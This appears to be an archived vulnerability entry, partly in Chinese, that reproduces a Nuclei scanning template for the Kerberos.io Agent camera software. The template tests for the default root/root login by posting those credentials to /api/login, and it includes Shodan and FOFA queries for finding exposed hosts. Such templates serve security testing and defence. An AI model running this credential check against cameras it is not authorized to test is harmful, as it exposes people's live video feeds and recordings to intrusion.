---
title: 'kerberos-agent-default-login: Kerberos.io Agent - Default Login'
cve: ''
severity: 高危
type: ''
vendor: kerberos-io
product: agent
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kerberos-io/kerberos-agent-default-login.yaml
biupoc_url: https://poc.biu.life/ti/oqCYGmkjOVBwfUUH8uClKbbRWXLNZ0i43n_0BFR7fNoaDVnD_76CUUqXybpOHE7kYJSjPSaFNmnx7TQ_p4OeH0aRS3Zm8pf0mZU
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kerberos-io/kerberos-agent-default-login.yaml
---

# kerberos-agent-default-login: Kerberos.io Agent - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oqCYGmkjOVBwfUUH8uClKbbRWXLNZ0i43n_0BFR7fNoaDVnD_76CUUqXybpOHE7kYJSjPSaFNmnx7TQ_p4OeH0aRS3Zm8pf0mZU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：agent
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Kerberos.io Agent accepts the username root with the password root when the AGENT_USERNAME and AGENT_PASSWORD environment variables are not set. An attacker who logs in can watch the live camera stream, download recordings.

## PoC

```yaml
id: kerberos-agent-default-login

info:
  name: Kerberos.io Agent - Default Login
  author: s4e-io
  severity: high
  description: |
    Kerberos.io Agent accepts the username root with the password root when the AGENT_USERNAME and AGENT_PASSWORD environment variables are not set. An attacker who logs in can watch the live camera stream, download recordings.
  reference:
    - https://github.com/kerberos-io/agent/blob/v3.14.3/README.md#access-the-kerberos-agent
    - https://github.com/kerberos-io/agent/blob/v3.14.3/machinery/src/routers/http/jwt_middleware.go
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    vendor: kerberos-io
    product: agent
    shodan-query: http.title:"Kerberos Agent"
    fofa-query: title="Kerberos Agent"
  tags: kerberos-agent,kerberos-io,iot,camera,default-login,vuln

variables:
  username: "root"
  password: "root"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<title>Kerberos Agent")'
        condition: and
        internal: true

  - raw:
      - |
        POST /api/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "json")'
          - 'contains_all(body, "\"code\":200", "\"role\":\"admin\"", "\"username\":\"root\"", "\"expire\":")'
        condition: and
# digest: 4b0a00483046022100ae68623a99ecee3b13cb82e947d1963fa0bf51339f51bfce385aac757620eeb9022100aec4c6c51985a65f827f187fe7e60f3435a0030c3bbd785590f82c4b62a160bb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_kerberos-agent-default-login-kerberos-io-agent-default-login.yaml`](../../pocs/2026/2026_kerberos-agent-default-login-kerberos-io-agent-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kerberos-io/kerberos-agent-default-login.yaml
